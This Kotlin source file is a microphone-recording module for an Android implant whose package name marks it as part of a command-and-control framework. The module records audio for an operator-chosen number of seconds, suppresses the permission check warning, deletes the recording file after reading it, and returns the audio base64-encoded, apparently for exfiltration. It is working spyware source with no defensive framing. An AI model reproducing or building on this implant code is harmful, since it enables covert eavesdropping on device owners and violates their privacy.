package com.c2.implant.modules

import android.annotation.SuppressLint
import android.content.Context
import android.media.MediaRecorder
import android.os.Build
import android.util.Base64
import kotlinx.serialization.json.*
import java.io.File

class MicModule : Module {
    override val name = "mic"

    @SuppressLint("MissingPermission")
    override suspend fun execute(ctx: Context,
                                 args: JsonObject): JsonObject {
        val seconds = args["seconds"]?.jsonPrimitive?.intOrNull ?: 10
        return try {
            val out = File(ctx.cacheDir,
                "mic_${System.currentTimeMillis()}.m4a")
            val recorder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S)
                MediaRecorder(ctx)
            else @Suppress("DEPRECATION") MediaRecorder()
            recorder.setAudioSource(MediaRecorder.AudioSource.MIC)
            recorder.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
            recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
            recorder.setOutputFile(out.absolutePath)
            recorder.prepare()
            recorder.start()
            Thread.sleep(seconds * 1000L)
            recorder.stop(); recorder.release()
            val bytes = out.readBytes()
            out.delete()
            buildJsonObject {
                put("status", "ok")
                put("format", "m4a")
                put("duration", seconds)
                put("data", Base64.encodeToString(bytes, Base64.NO_WRAP))
            }
        } catch (t: Throwable) {
            buildJsonObject {
                put("status", "error")
                put("error", "mic_failed:${t.message}")
            }
        }
    }
}
